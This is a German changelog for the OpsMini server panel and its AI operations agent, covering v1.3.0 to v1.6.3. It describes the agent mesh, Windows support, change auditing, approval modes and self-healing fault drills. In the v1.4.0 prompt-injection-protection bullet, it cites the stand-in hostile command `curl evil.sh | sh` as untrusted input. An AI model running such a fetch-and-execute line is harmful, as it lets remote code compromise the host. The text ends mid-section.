# Änderungsprotokoll

Änderungsaufzeichnungen der einzelnen Versionen.

## v1.6.3 (2026-12-29)

Dieses Release ergänzt **Ein-Klick-Upgrades aus OpsAnt**: Verwaltete OpsMini-Knoten lassen sich direkt aus der Konsole aktualisieren, ohne Befehle auf den Zielrechnern auszuführen.

### Neue Funktionen

- **Eigener Upgrade-Kanal**: `UpgradeTask` / `UpgradeAck` und das `upgrade_capable`-Merkmal über gRPC. Die Steuerungsebene sendet nur Paket-URL und sha256; der Knoten lädt die Binärdatei selbst per HTTP.
- **Gestaffelte Ausführung**: Standardmäßig fünf Knoten pro Batch; der nächste Batch startet erst nach Bestätigung der Zielversion.
- **Automatisches Rollback**: Die alte Binärdatei wird gesichert; bleibt die Registrierung im Beobachtungsfenster aus, wird das Backup wiederhergestellt.
- **Windows-Unterstützung**: Der Windows-Dienst wird über eine SCM-Wiederherstellungsaktion neu gestartet, mit demselben Ablauf wie unter Linux.
- **Geführtes Bootstrap**: Knoten vor v1.6.3 erhalten einmalig ein plattformseitig ausgeführtes Installationsskript.
- **Sichtbarer Fortschritt**: Versionsmatrix, Phasen pro Knoten und Fortschrittsbalken; maßgeblich ist die beim Reconnect gemeldete Version.

### Hinweise zum Upgrade

- Passendes OpsAnt-v2.4.0-Image erforderlich (neue Steuerungsebene, Frontend und v1.6.3-Pakete).
- Die Verbindung fällt kurzzeitig aus; Prometheus-`up`-Ziele erholen sich danach.

## v1.6.2 (2026-12-29)

Neu: **authentifizierte Metrik-Erfassung**. Nach der Aufnahme in OpsAnt wird Basic Auth für `/metrics` pro Knoten standardmäßig aktiviert; zufällig erzeugte Zugangsdaten werden verschlüsselt übertragen, sodass Diagramme direkt nach der Aufnahme Daten zeigen.

### Neu

- **Auth standardmäßig aktiv**: Registrierung/Reconnect übernimmt die versiegelten Zugangsdaten automatisch; ein Passwort pro Knoten, nur ein nicht umkehrbarer Fingerabdruck wird angezeigt
- **Weiterhin abschaltbar**: Das Panel unterstützt `/metrics` weiterhin ohne Authentifizierung (z. B. für ein eigenständiges Prometheus). Löscht ein Benutzer die Zugangsdaten, registriert OpsAnt kein unauthentifiziertes Ziel und setzt es nicht zurück
- **gRPC-Erweiterung**: `ExporterConfig` / `ApplyExporterConfig` / `ExporterAck` und `exporter_capable`, mit token-abgeleiteter AES-256-GCM-Verschlüsselung und Revision-Idempotenz
- **Optionale CIDR-Allowlist** für `/metrics` zusätzlich zu Basic Auth

### Upgrade

- Passendes OpsAnt-v2.4.0-Image (neue Control Plane und Frontend) erforderlich; Knoten vor v1.6.2 erhalten keine Zugangsdaten und werden nicht als Scrape-Ziel registriert
- Diagramme fragen über die eindeutige Knoten-ID (`opsmini-xxxxxxxxxxxx`) ab; die UI zeigt weiterhin Hostname und IP
- Linux: `curl -fsSL https://opsmini.com/install.sh | sudo bash`; Windows: `irm https://opsmini.com/install.ps1 | iex` in einer Admin-PowerShell

## v1.6.1 (2026-12-28)

Dieses Release ergänzt die **Massenverteilung der AI-Konfiguration**: Nach der Verbindung mit OpsAnt können Anbieter, Modell und API-Key in OpsAnt unter „Systemeinstellungen → AI-Konfiguration" in einem Vorgang an alle (oder ausgewählte) OpsMini-Knoten verteilt werden.

### Neu

- **Automatische Vererbung**: neue oder neu verbundene Knoten übernehmen die aktuelle AI-Konfiguration bei der Registrierung
- **Überschreibungsstrategie**: bei vorhandenem API-Key wahlweise „überschreiben" (Standard) oder „überspringen"; andere Felder werden trotzdem aktualisiert
- **Sichere Übertragung**: der API-Key wird mit einem aus dem gemeinsamen Token abgeleiteten Schlüssel verschlüsselt; Quittungen und UI zeigen nur einen nicht umkehrbaren Fingerabdruck
- **Revisions-Idempotenz**: monoton steigende Revision, doppelte oder ältere Verteilungen werden ignoriert, offline Knoten holen bei der Registrierung auf

### Upgrade-Hinweise

- Erfordert das passende OpsAnt-v2.4.0-Image; Knoten älter als v1.6.1 werden als „Upgrade erforderlich" gemeldet
- Linux: `curl -fsSL https://opsmini.com/install.sh | sudo bash`; Windows: `irm https://opsmini.com/install.ps1 | iex` in einer Administrator-PowerShell

## v1.6.0 (2026-12-27)

Das Hauptthema dieser Version ist die **Agent-Mesh-Anbindung**: Sobald OpsMini mit OpsAnt verbunden ist, wird es automatisch Mitglied im Agent Mesh — es nimmt von anderen Mitgliedern delegierte Betriebsaufgaben an und veröffentlicht das MCP-Toolset des Panels im Mesh. Dazu kommen drei Fehlerbehebungen: Zombie-bash-Prozesse des Web-Terminals, SQLite-Lock-Konflikte beim Start und ein Umgehen des Login-Rate-Limits.

### Agent Mesh (neu)

- **Automatischer Beitritt** — OpsAnt wie gewohnt verbinden (`--server-addr` / `--server-token` als Installationsparameter oder die Karte „Mit OpsAnt verbinden“). Control-Plane-URL, Beitrittstoken, Dienstname und Labels kommen im Registrierungs-Ack von OpsAnt; weitere Mesh-Einstellungen gibt es nicht. Ohne OpsAnt (oder mit einem OpsAnt ohne Mesh-Unterstützung) wird das Mesh gar nicht erst gestartet und das Verhalten bleibt unverändert.
- **A2A-Betriebsagent** — wird als `a2a://opsmini.<Hostname>` veröffentlicht; andere Mitglieder können Aufgaben an den KI-Agenten dieses Hosts delegieren.
- **MCP-Toolset im Mesh** — ist der MCP-Server des Panels aktiv, wird `/mcp` zusätzlich als `mcp://opsmini.<Hostname>-mcp` veröffentlicht, sodass andere Mitglieder es finden und aufrufen können. Ein Umschalten von MCP oder ein Token-Wechsel veröffentlicht sofort neu — ohne Wiederverbinden oder Neustart.
- **Ausführungsgrenze für eingehende Delegationen** — delegierte Aufgaben laufen nach der Unattended-Regel: Tools, die eine menschliche Bestätigung (Stufe confirm) benötigen, werden direkt abgelehnt, nur Lese- und automatische Tools sind erlaubt. Eine Remote-Delegation kann die Freigabe also nicht umgehen, um risikoreiche Schreibzugriffe auszuführen. Risikoreiche MCP-Tools bleiben weiterhin durch den Panel-Schalter begrenzt.
- **Nachvollziehbar** — Audit-Einträge für Remote-MCP-Aufrufe nennen den Aufrufer (`mesh:<principal>@<peer>`), und A2A-Sitzungstitel tragen die Aufruferkennung (`Agent Mesh · …`), sodass sich die Herkunft einer Aufgabe zurückverfolgen lässt.
- **Keine eingehenden Ports** — Knoten kommunizieren per libp2p, direkt wenn möglich, sonst über den Relay der Control Plane (Ende-zu-Ende-verschlüsselt). Ausgehender Zugriff auf OpsAnt `4507` (gRPC) und `8012` (HTTPS/WSS) genügt.
- **Sichtbarer Status** — die Karte „Mit OpsAnt verbinden“ zeigt einen gemeinsamen Status (verbunden / verbindend / teilweise verfügbar / nicht verbunden); Knoten-ID, Mesh-Dienst, verbundene Router, Ablauf der Anmeldedaten und Fehler stehen im eingeklappten Bereich „Erweitert“.

### Fehlerbehebungen

- **Web-Terminal hinterließ beim Schließen eine Zombie-bash** — jede geschlossene Sitzung ließ ein `[bash] <defunct>` zurück, das sich mit der Zeit ansammelte. Das Schließen sammelt nun das Kind ein (wartet höchstens 5 Sekunden, ohne das Schließen zu blockieren).
- **`database is locked` beim Start** — bei gleichzeitigen Schreibern schlug der zweite sofort fehl und das MCP-Token konnte kurz leer lesen. SQLite-Verbindungen erhalten jetzt standardmäßig `busy_timeout=10000`.
- **Login-Rate-Limit ließ sich mit gefälschten Forwarding-Headern umgehen** — `X-Forwarded-For` / `X-Real-IP` werden nicht mehr standardmäßig vertraut. Hinter einem Reverse-Proxy die vertrauenswürdigen Proxy-IPs/CIDRs (kommagetrennt) über `OPSMINI_TRUSTED_PROXIES` setzen.

### Upgrade

- Linux: `curl -fsSL https://opsmini.com/install.sh | sudo bash` — überschreibt die laufende Version, migriert die Datenbank, behält Passwort und Konfiguration
- Windows: in einer PowerShell als Administrator `irm https://opsmini.com/install.ps1 | iex` ausführen
- Das Schema aktualisiert sich per `AutoMigrate`; kein manueller Schritt nötig
- Beim Verbinden mit einem Mesh-fähigen OpsAnt entsteht `mesh/` im Datenverzeichnis (Identitätsschlüssel + Anmeldedaten). Für Neuinstallation oder Umzug mit erhaltener Mesh-Identität dieses Verzeichnis sichern; das Trennen im Panel löscht es
- Hinter einem Reverse-Proxy: `OPSMINI_TRUSTED_PROXIES=<Proxy-IPs oder CIDRs, kommagetrennt>` setzen, sonst wird jede Anfrage der Proxy-Adresse zugerechnet

## v1.5.0 (2026-11-15)

Zwei große Themen in dieser Version: **Unterstützung für Windows-Hosts** und der **KI-Agent, der von „Anomalien sehen“ zu „sicher handeln“ übergeht**. Neu sind außerdem **Notfall-Übungen** — echte Fehler auslösen, um zu belegen, dass Erkennung und Reaktion tatsächlich funktionieren.

### Windows-Unterstützung (neu)

Eine Binary, zwei Plattformen.

- Eine einzelne exe, als Windows-Dienst (SCM) registriert, startet beim Booten; Programm unter `C:\Program Files\OpsMini`, Daten unter `C:\ProgramData\OpsMini`
- Ein-Zeilen-Installation: in einer PowerShell als Administrator `irm https://opsmini.com/install.ps1 | iex`
- ConPTY-Kommandozeilenterminal plus Grafikterminal: Live-Bild, Maus und Tastatur lassen sich direkt übernehmen
- Metriknamen kompatibel zu windows_exporter 0.32.1, vorhandene Grafana-Dashboards funktionieren unverändert
- Windows-spezifische Baseline-Prüfungen: UAC, Firewall, RDP, SMBv1, Defender, Freigaben
- Plattformschicht: Shell, Datenträger, Prozess, Pfad, Firewall und Dienstverwaltung jeweils pro Plattform implementiert

Einige Unterschiede, die man vor der Installation kennen sollte:

- **Logs und Anmeldeereignisse werden noch nicht erfasst.** Diese Sammler lesen Textlogs; unter Windows liegen dieselben Daten im Ereignisprotokoll (.evtx) und erfordern die EvtQuery-API, die diese Version nicht implementiert. Log-Wachstum, SSH-Brute-Force und Anmeldeanomalien lösen unter Windows daher nicht aus und erscheinen auch nicht in der Oberfläche — was sichtbar ist, funktioniert. Wir zeigen keine Module, die immer null wären.
- **Websites, Datenbanken und Ein-Klick-Deploy gibt es nur unter Linux**; diese APIs antworten unter Windows mit 501.
- **Die CPU-Sättigungsübung ist unter Windows nicht verfügbar**: Die Lastprozesse lassen sich nicht zuverlässig zurückholen, und eine zurückbleibende Schleife ist schlimmer als keine Übung.

### Vertrauen und geschlossener Reaktionskreislauf

Der Schwerpunkt dieser Version ist nicht „klüger“, sondern „vertrauenswürdiger“ — jede Schlussfolgerung muss auf Belege zurückführbar sein, jede Aktion umkehrbar.

- **Vorfälle warten auf Freigabe**: Im assist-Modus laufen riskante Aktionen nicht direkt, sondern warten auf Ihre Freigabe oder Ablehnung im Panel. Bisher gab es diesen Modus nur als Schalter ohne Funktion.
- **Vierteiliger Bericht**: Fakten / Schlussfolgerung / Aktionen / Ergebnis getrennt geschrieben. Man erkennt sofort, was beobachtet und was vermutet wurde.
- **Unabhängige Prüfung nach der Aktion**: Das „erledigt“ des Werkzeugs gilt nicht mehr als Ergebnis; der reale Zustand wird kurz danach erneut geprüft.
- **Rollback für Reaktionswerkzeuge**: Jeder Schreibvorgang wird protokolliert, umkehrbare Aktionen werden wirklich zurückgenommen, nicht umkehrbare ausdrücklich benannt statt als rückgängig ausgegeben.
- **Vorabprüfung des Wirkungsradius**: Vor der Ausführung wird berechnet, wen die Aktion trifft; ist der Radius zu groß, wird gestoppt.
- **Token-Budgets greifen wirklich**: Die Einstellung existierte, tat aber nichts. Jetzt begrenzt pro Vorfall und pro Tag; bei Überschreitung heißt es „Budget erschöpft“ statt „Lauf fehlgeschlagen“.
- **Rauschunterdrückung**: Wartungsfenster, Tageslimit für Benachrichtigungen, Unterbrecher bei wiederholten Fehlschlägen.
- **Sitzungsübergreifendes Gedächtnis**: Der Agent merkt sich frühere Bewertungen und Ihre Vorlieben, statt jedes Mal neu zu fragen.
- **Als Text geschriebene Werkzeugaufrufe gelten nicht als Ergebnis**: Bei Parse-Fehlern wird erneut versucht, statt Ihnen einen JSON-Block als Bericht zu übergeben.

### Änderungsanalyse

- **Metrikvergleich vor/nach der Änderung**: Wurde es schlechter? Beantwortet mit zwei Zeitfenstern beiderseits der Änderung.
- **Änderungs-Zeitachse**: Stündlich aggregiert, mit Anteil verdächtiger Einträge.
- **Einstellungen zur Änderungserfassung**: Quellen, überwachte Verzeichnisse und Ausschlüsse sind im Panel einstellbar.
- **Sammler-Baselines persistiert**: Ein Neustart lernt nicht mehr bei null, und der Ist-Zustand des Systems wird nicht als „Änderung“ gemeldet.

### Notfall-Übungen (neu)

„Bevor eine Richtlinie auf auto gestellt wird, den Fehler einmal wirklich auslösen.“

Sechs injizierbare, selbstheilende Fehler: CPU-Sättigung, Log-Flut, abgelegte Webshell-Probe, fehlschlagender Cronjob, volllaufende Festplatte, Docker aus. Jeder hat eine TTL und stellt sich selbst wieder her; ein Neustart räumt Reste auf — Reste sind echte Fehler.

Jede Karte beantwortet direkt „hat das System es bemerkt?“ und listet sowohl **Alarme** als auch **Vorfälle** seit Übungsbeginn. Metrikfehler erzeugen Alarme, aber keine Vorfälle; nur Vorfälle zu zeigen, ließe „nichts erkannt“ vermuten.

Gemessen auf einem 2-Kern-Cloudhost: Log-Flut in 12 s erkannt; Webshell-Probe in 18–56 s; Festplatte auf 92 % löste nach 90 s einen kritischen Alarm aus; CPU-Sättigung feuerte pünktlich nach 5 Minuten; ein fehlschlagender Job nach 5 Minuten. Nach der Wiederherstellung war alles sauber.

### Sicherheit

- **Compliance-Bericht exportieren**: Eine einzelne HTML-Datei mit Bewertung, Baseline-Details, Risiken und Empfehlungen, direkt weitergabefähig.
- **Sicherheitsbefunde am Event-Bus**: Unter auto ist als einzige Aktion das Quarantänisieren einer Datei erlaubt, alles andere braucht einen Menschen.
- **Pfade der Dateiintegrität konfigurierbar**: Wildcards und beliebige Verzeichnistiefe.
- **Alarmunterdrückung**: Dieselbe Regel benachrichtigt höchstens einmal pro 30 Minuten.

### Fehlerbehebungen

Fast alle Korrekturen zeigten sich erst bei einer Neuinstallation auf einer sauberen Maschine:

- **Neue Dateien wurden nie erkannt**: Die Dateiintegrität verglich nur bestehende Baselines, eine frisch hochgeladene Webshell war unsichtbar — genau das, wofür die Funktion da ist
- **Fehlgeschlagene Panel-Cronjobs schrieben keinen Status**: Die Liste zeigte immer einen leeren Status, und der Alarm „fehlgeschlagene Jobs“ ergab immer 0
- **Ohne konfiguriertes KI-Modell wurden Vorfälle als fehlgeschlagen markiert**: Direkt nach der Installation wurde jede Anomalie zu einem roten failed
- **„Kein Modell“ löste den Richtlinien-Unterbrecher aus**: Zwei Läufe nach der Installation deaktivierten die Richtlinie, die danach nie wieder feuerte
- **Leere Datenbank meldete beim ersten Start 65 „Änderungen“**: Der Paket-Sammler spielte die Installationshistorie als gerade geschehen ab
- **Datei mit initialem Passwort lag an unbestimmter Stelle**: Ein relativer Pfad landete im Arbeitsverzeichnis des Prozesses, bei manuellem Start war das Passwort nicht auffindbar
- **Ein Tippfehler im Rollennamen legte trotzdem einen Benutzer an**: Ergebnis war ein Konto ohne Rechte, ohne jeden Hinweis
- **Nur-Lese-Benutzer konnten das Vorfallzentrum nicht öffnen, wer es konnte, durfte auch freigeben**: Ansehen und Handeln sind jetzt getrennte Rechte
- **Download des Wurzelverzeichnisses lieferte 500**: Dateien unter /proc und an Mountpunkten lassen sich öffnen und scheitern beim ersten Lesen
- **„Nicht vorhanden“ und „falscher Parameter“ lieferten beide 500**: Verzeichnis-Download, gelöschter Container und fehlende App geben jetzt 400 / 404
- **„Seit N Minuten anhaltend“ griff nie**: Ein einzelner Messwert über der Schwelle löste den Alarm aus
- **Die Docker-Übung blieb nicht unten**: docker.socket war aktiv, und das Container-Polling des Panels startete Docker wieder
- **Das Rollen-Seeding beim Start war eine zweite Implementierung**: Die Rechte-Ergänzung griff beim Upgrade überhaupt nicht

### Upgrade

- Linux: `curl -fsSL https://opsmini.com/install.sh | sudo bash` — überschreibt die laufende Version, migriert die Datenbank, behält Passwort und Konfiguration
- Windows: in einer PowerShell als Administrator `irm https://opsmini.com/install.ps1 | iex`
- Das Schema aktualisiert sich über `AutoMigrate`, kein manueller Schritt nötig
- Eingebaute Rollen werden **nur ergänzend** befüllt: neue Rechte kommen hinzu, manuell angepasste Vergaben bleiben erhalten
- Insgesamt 265 Unit-Tests, alle grün

## v1.4.2 (2026-11-09)

Behebt die Single-Sign-on-Anmeldung aus OpsAnt und verschlankt das Installationspaket.

**Behebt „sso login disabled"**

Der Sprung aus OpsAnt ins Panel scheiterte mit der Meldung, die Anmeldung ohne Passwort sei deaktiviert. Zwei Probleme griffen ineinander:

- Das gemeinsame Secret wird jetzt pro Anfrage gelesen: zuerst Panel-Einstellungen, dann `config.yaml` als Rückfall — statt eines Schnappschusses beim Start (der mit Standardkonfiguration leer ist)
- Die Identitätsprüfung akzeptiert sowohl die Instanz-ID des Panels als auch den Hostnamen und passt damit zu dem, was OpsAnt in die Payload signiert
- Fehler werden unterschieden: Schalter aus / Secret fehlt / Signatur falsch / abgelaufen / Identität passt nicht — statt pauschal „deaktiviert"

**Kleineres Installationspaket**

linux/amd64 schrumpft von 50 MB auf 38 MB, arm64 von 47 MB auf 36 MB. Schnellerer Download, schnellere Installation.

## v1.4.1 (2026-11-06)

Patch-Release. Behebt drei Dinge, die im Alltag auftreten, und ergänzt eine Möglichkeit, Hosts in Multi-Maschinen-Setups auseinanderzuhalten.

**Instanz-ID des Panels (neu)**

Jedes Panel erzeugt beim ersten Start eine `opsmini-xxxxxxxxxxxx` und speichert sie dauerhaft (maßgeblich ist die Datenbank, im Datenverzeichnis liegt eine Kopie für Skripte), und meldet sie bei der Registrierung an OpsAnt. Damit lässt sich unterscheiden, welche Maschine gemeint ist, wenn Hostnamen kollidieren oder NAT mehrere Maschinen über dieselbe Ausgangs-IP schickt. Wird unter dem Dashboard-Titel angezeigt, Klick kopiert sie.

**Verbindungstest für OpsAnt (neu)**

Bisher ließen sich Adresse und Token nur speichern; ob sie funktionieren, zeigte erst das Log. "Verbindung testen" führt nun eine echte Registrierung aus (TCP-Verbindung → gRPC-Stream → Registrierung → auf Antwort warten) und ordnet den Fehler einer von drei Ursachen zu: Adressformat, Netz nicht erreichbar, Token abgelehnt. Der Test nutzt eine Einweg-Identität, trennt also die laufende Verbindung nicht und speichert nichts.

**Umgebungsvariablen des Terminals (Fehler behoben)**

Das Panel läuft als systemd-Systemdienst, und systemd setzt für solche Dienste kein `HOME`. Im Terminal schlug daher `cd` mit `HOME not set` fehl, `~` wurde nicht expandiert, und vim / git übersprangen still `~/.vimrc` und `~/.gitconfig`. `HOME`, `USER`, `LOGNAME`, `SHELL` und `PWD` werden jetzt für den aktuellen Benutzer aus `/etc/passwd` ermittelt.

**Sonstiges**

- `install.sh -n` (nur Ausgabe, keine Installation) zeigt kein Anfangspasswort mehr, das nach der Installation ungültig ist

## v1.4.0 (2026-11-02)

**Von „handlungsfähig“ zu „Handeln mit Belegen“**

v1.3 hat den Agenten gelehrt, Probleme selbst zu erkennen und im Rahmen der Grenzen zu handeln. v1.4 ergänzt die andere Seite: **vor dem Handeln erst klären, was passiert ist**, und nach dem Handeln sagen können, was getan wurde und ob es rückgängig gemacht werden kann.

In einem Satz: **Jede Änderung auf dem Host wird protokolliert, bewertet und verknüpft; jede Aktion wird verbucht und ist rückrollbar.**

**Änderungswahrnehmung (neu)**

Der häufigste Satz bei der Betriebsfehlersuche lautet „Ich weiß nicht, was passiert ist, seit es zuletzt in Ordnung war“. Diese Version schließt diese Lücke.

- Sechs Änderungsquellen werden permanent erfasst: Konfigurationsdateien (zeilenweises Diff), Softwarepakete, Dienststatus, Kontoberechtigungen, Firewall-Regeln, geplante Aufgaben
- Die Zuordnung erfolgt in drei Stufen und wird wahrheitsgemäß angezeigt: `已确认` (konkrete Person identifizierbar) / `推断` (wahrscheinlich wer) / `未知`. Es wird nicht mit dem Wort „System“ übertüncht
- Jeder Eintrag trägt den Hash des vorherigen und bildet eine **manipulationssichere Kette**, die jederzeit verifiziert werden kann; bei Löschung oder Änderung bricht sie an dieser Stelle
- Diff wird vor dem Speichern in die Datenbank **maskiert** (`password=`, `api_key=`, private Schlüsselblöcke)
- **Regelprüfung** vergibt zunächst mit 0 Token eine Bewertung (0–1, mit drei bis fünf Begründungen): kritischer Pfad, ob der Akteur bestätigt werden kann, ob die Quelle öffentlich ist, ob außerhalb der Arbeitszeit, ob zeitgleich Hochrisikoereignisse vorliegen, ob durch den Paketmanager erzeugt … Erst bei Einstufung als verdächtig (≥0.55) wird das Ereignis eskaliert und der Agent geweckt
- Der Agent erhält das **Original-Diff** für die Tiefenanalyse und gibt „Bewertung / Begründung / Empfehlung“ aus, hat aber **keinerlei Schreibrechte**
- Bekanntes Rauschen kann über **Ignorierregeln** (mit `**`-Wildcards) ausgeblendet werden; bei Treffer wird nicht einmal ein Ereignis erzeugt
- Bei Konfigurations- und Kontoänderungen wird ein Snapshot der Originaldatei aufbewahrt, der direkt aus der Detailseite zurückgerollt werden kann; bei Fehlschlag kann erneut zurückgerollt werden

**Angriffskette und Behandlungs-Transaktion (Abschluss des autonomen Regelkreises)**

- **Angriffskette**: „WebShell landet → verdächtiger Prozess → externe Verbindung zur Steuerung“ wird zu einem Eindringling verknüpft, fünf Glieder, gemeinsame Indikatoren + Bewertung zeitlicher Nähe (≥0.45 wird eingegliedert). Bewusst streng gefasst: Einzelnes Brute-Force öffnet keine Kette, Indikatoren und Log-Explosionen werden niemals eingegliedert, **eine Änderung wird nur dann als Glied „Persistenz“ eingegliedert, wenn drei Bedingungen gleichzeitig erfüllt sind**: als verdächtig eingestuft + an einer Position geändert, die einen Neustart übersteht + in der Kette ist bereits Landung oder externe Verbindung aufgetreten
- **Behandlungs-Transaktion**: Reversible Aktionen (Isolieren/Einfrieren/Sperren/Abschneiden/Snapshot) werden bei fehlgeschlagener Behandlung **automatisch in umgekehrter Reihenfolge zurückgerollt**; irreversible Aktionen werden ausdrücklich mit „N Elemente nicht rückgängig machbar“ aufgeführt, ohne vorzutäuschen, sie seien rückgängig gemacht worden. Im Panel kann eine einzelne Aktion manuell zurückgerollt werden
- **Shadow-Nachbetrachtung**: Behandlungen, die im Shadow-Modus liefen, werden im Nachhinein anhand der Fakten als `would_help` / `unnecessary` / `unknown` bewertet – aufeinanderfolgende `unnecessary` zeigen, dass die Schwelle angezogen werden sollte, aufeinanderfolgende `would_help` zeigen, dass auf assist hochgestuft werden kann
- **Feedback-Dämpfung**: Wird dieselbe Ereignisgruppe innerhalb von 7 Tagen zweimal ignoriert, wird der Agent danach nicht mehr geweckt (aber weiterhin protokolliert)
- **Bei fehlgeschlagener Verifikation automatisch ein Wiederholungsversuch**, wobei die zuletzt blockierte Aktion und das Verifikationsergebnis an das Modell zurückgegeben werden, um dieselbe Annahme zu vermeiden
- Änderungsseite und Angriffskette sind **in beide Richtungen verlinkt**; jedes Glied der Angriffskette kennzeichnet seine Quelle (WebShell / verdächtiger Prozess / externe Netzwerkverbindung / Änderung)

**Ereignis-Rauschunterdrückung**

Metrik-Alarme und Log-Explosionen werden nun „solange das Ereignis nicht behandelt ist, dauerhaft zusammengefaltet“ – eine CPU-Regel erzeugt nicht mehr über Nacht acht zu behandelnde Einträge. Das Fenster für Anmelde-Anomalien wurde von 1 Stunde auf einen halben Tag erweitert. Tritt ein Ereignis nach seiner Behandlung erneut auf, wird wie gewohnt ein neues erzeugt; Wiederauftreten wird nicht verschluckt.

**Plugin-System (neu)**

Der Kern erledigt nur, was alle Hosts benötigen; Geschäftsfähigkeiten werden an Plugins ausgelagert.

- Plugins sind **eigenständige Prozesse**, die über einen Unix-Socket zeilengetrenntes JSON für Metriken, Ereignisse und Heartbeat melden; ein Absturz beeinträchtigt das Panel nicht
- Das Paket muss sha256 und ed25519-Signatur mitbringen; bei der Installation werden nacheinander Signatur, `apiVersion`, Plattform und Versionsanforderung geprüft
- Lebenszyklus: Installation → Aktivierung → Betrieb → Deaktivierung → Upgrade (alte Version bleibt für Rollback erhalten) → Löschen
- **Ehrliche Anmerkung**: Die Plugins dieser Version laufen unter demselben Benutzer wie das Panel, **ohne** eigenständigen Systembenutzer und cgroup-Beschränkung; `capabilities` ist eine Deklaration, keine Durchsetzung. Die Bedeutung der Signatur ist „Quelle vertrauenswürdig“, nicht „Verhalten sicher“
- Vor der Installation muss in den Einstellungen ein öffentlicher Schlüssel konfiguriert oder der unsigned-Modus aktiviert werden (nach Änderung ist ein Neustart des Panels erforderlich); offizielle Plugin-Pakete sind noch nicht veröffentlicht, eine leere Plugin-Seite ist der erwartete Zustand

**Sicherung und Wiederherstellung (neu)**

- Drei Sicherungsobjekte: Verzeichnis/Datei, `mysql:库名`, `redis:路径`, `tar.gz` + `manifest.json` (inklusive sha256 pro Segment)
- Die Sicherung ist echtes Ein-Klick; **die Wiederherstellung nicht**: Vorprüfung → automatischer Snapshot vor der Wiederherstellung → Ausführung → automatischer Rollback bei fehlgeschlagener Gesundheitsprüfung, und der Snapshot-Name muss zur Bestätigung eingegeben werden
- Die Aufbewahrungsanzahl wird pro gesamtem Verzeichnis bereinigt, einzelne Segmente werden niemals gelöscht
- Die Sicherung ist **der vierte Typ geplanter Aufgaben** und nutzt dieselbe Engine wie die manuelle Sicherung; Fehlschläge werden in den Aufgabenstatus zurückgeschrieben und lösen den Alarm „Anzahl fehlgeschlagener Sicherungen“ aus
- Der Code für Remote-Speicher (S3-kompatibel / SFTP) ist fertig, ist aber **in dieser Version nicht Teil der Lieferung**; er wird erst nach manueller Konfiguration in `config.yaml` wirksam und wurde nicht auf echter Hardware abgestimmt

**Sonstiges**

- Alarmregeln 12 → 24, Baseline-Prüfung 13 → 45 Punkte
- Die Anbindung großer KI-Modelle unterstützt vier Protokolle: OpenAI / Anthropic / Azure / Gemini; die Modellliste kann abgerufen und ausgewählt werden, Modellnamen müssen nicht mehr manuell eingegeben werden
- **Injektionsschutz** für Agent-Prompts: Nicht vertrauenswürdige Inhalte (Diff-Text, Benutzernamen, Pfade) können keine Absatzgrenzen fälschen oder Code-Fences vorzeitig schließen; der Inhalt selbst wird nicht verändert – `curl evil.sh | sh` muss unverändert an das Modell übergeben werden, er ist die Schlussfolgerung
- Aggregierte Mitglieder im Ereigniszentrum können zum Anzeigen aller aufgeklappt werden (zuvor wurden nur die ersten angezeigt)
- Behoben: `/files/du` leerer Pfad dauerte 15 Sekunden, falsche Meldung des Ankers der Änderungskette bei Bestandsdatenbanken, Änderungstabelle auf Mobilgeräten wurde auf ein Zeichen pro Zeile zusammengedrückt
- Datenverzeichnis vereinheitlicht auf `/data/opsmini`, Deinstallation löscht das Verzeichnis

**Upgrade-Hinweis**

Für das Upgrade von v1.3.x genügt es, das Binary zu ersetzen und neu zu starten; die Datenbank migriert automatisch. Neue Standardrichtlinien wie `change-review` werden idempotent nach Namen ausgesät, auch alte Datenbanken erhalten sie. Plugins sind standardmäßig nicht aktiviert; durch das Upgrade wird nichts geladen.

## v1.3.0 (2026-10-28)

**Autonomer Agent: Von „Du fragst, er antwortet" zu „Er behält es selbst im Blick"**

Diese Version bringt OpsMini von einem „KI-Assistenten, der Anweisungen ausführt" zu einem permanenten Agenten, der „selbst Probleme erkennt, selbst urteilt und innerhalb deiner Grenzen handelt". Der Kern ist ein geschlossener Kreislauf von der Erfassung bis zur Verifikation – nicht nur ein paar weitere Buttons.

**Wahrnehmungsschicht (internal/sentinel)**

- Sechs Collector-Typen im Dauerbetrieb: Log-Explosion (stündliche EWMA-Baseline + harte Schwelle von 20MB/min), Anmelde-Anomalien (außerhalb der Arbeitszeit / erstmalig auftretende IP / Erfolg nach Brute-Force / `authorized_keys` gerade geändert), Skript-Ablage in Web-Verzeichnissen (14 WebShell-Merkmale, starke Merkmale direkt high), Prozess-Spawning (Web-Benutzer startet shell / curl / python), verdächtige ausgehende Verbindungen, Metrik-Alarme
- Erfassungsergebnisse werden einheitlich zu **Signal** normalisiert: Fingerprint-Deduplizierung, Persistenz in SQLite; Übergabe über prozessinternen channel, keine Message-Queue
- Erfassungsfrequenz gestaffelt 2s–20s, bei anomalen Logs wird der Prozess ermittelt, der die Datei hält, um „Log wächst, aber niemand weiß, wer schreibt" zu vermeiden

**Event-Center**

- Signale werden nach Fingerprint und Zeitfenster zu **Events** aggregiert; ein Event trägt Titel, Kategorie, Stufe, Objekt, Häufigkeit
- Sechs Filter (ausstehend / aufzuwecken / alle / erledigt / fehlgeschlagen / ignoriert) mit Zählern; bei Auswahl wird die Definition des jeweiligen Status angezeigt
- Event-Details lassen sich bis zu zugehörigen Signalen, Agent-Ausführungsprotokollen und der einzelnen Aktionskette (Tool, Parameter, Entscheidung, Rohausgabe) aufschlüsseln

**Policy-Engine (internal/trigger)**

- Fünf integrierte Policies sofort einsatzbereit: `webshell-respond`, `auth-anomaly`, `proc-anomaly` (nur critical), `log-growth` (Shadow-Modus), `net-anomaly` (standardmäßig deaktiviert)
- Drei Bedingungen müssen gleichzeitig erfüllt sein, um den Agenten zu wecken: Kategorie passt, Stufe erreicht Schwelle, nicht in Abklingzeit; andernfalls wird nur das Event protokolliert, **ohne Modellkontingent zu verbrauchen**
- Jede Policy kann einzeln Budgets konfigurieren: Anzahl Schreiboperationen, Modell-Schritte, Wall-Clock-Dauer, Token-Obergrenze; bei Überschreitung eines Werts wird gestoppt
- Policies sind Daten, kein Code: im UI hinzufügen/ändern/löschen, Schwellen anpassen, Modus wechseln, ohne Neustart

**Drei Betriebsmodi**

- `shadow` Nur beobachten: wie gewohnt Beweise sichern, Schlussfolgerungen und „was ich vorhätte" schreiben, keine einzige Schreiboperation ausführen – geeignet, um erst einige Tage zur Kalibrierung der Beurteilung zu laufen
- `assist` Unterstützen: Leseaktionen werden automatisch ausgeführt, jede Schreibaktion hält an und wartet auf Bestätigung – empfohlene Stufe für den Alltag
- `auto` Autonom: nur risikoarme Aktionen aus der `auto_tools`-Whitelist sind bestätigungsfrei, ab L2 ist immer ein menschliches OK nötig

**Irreversible Aktionen reversibel machen**

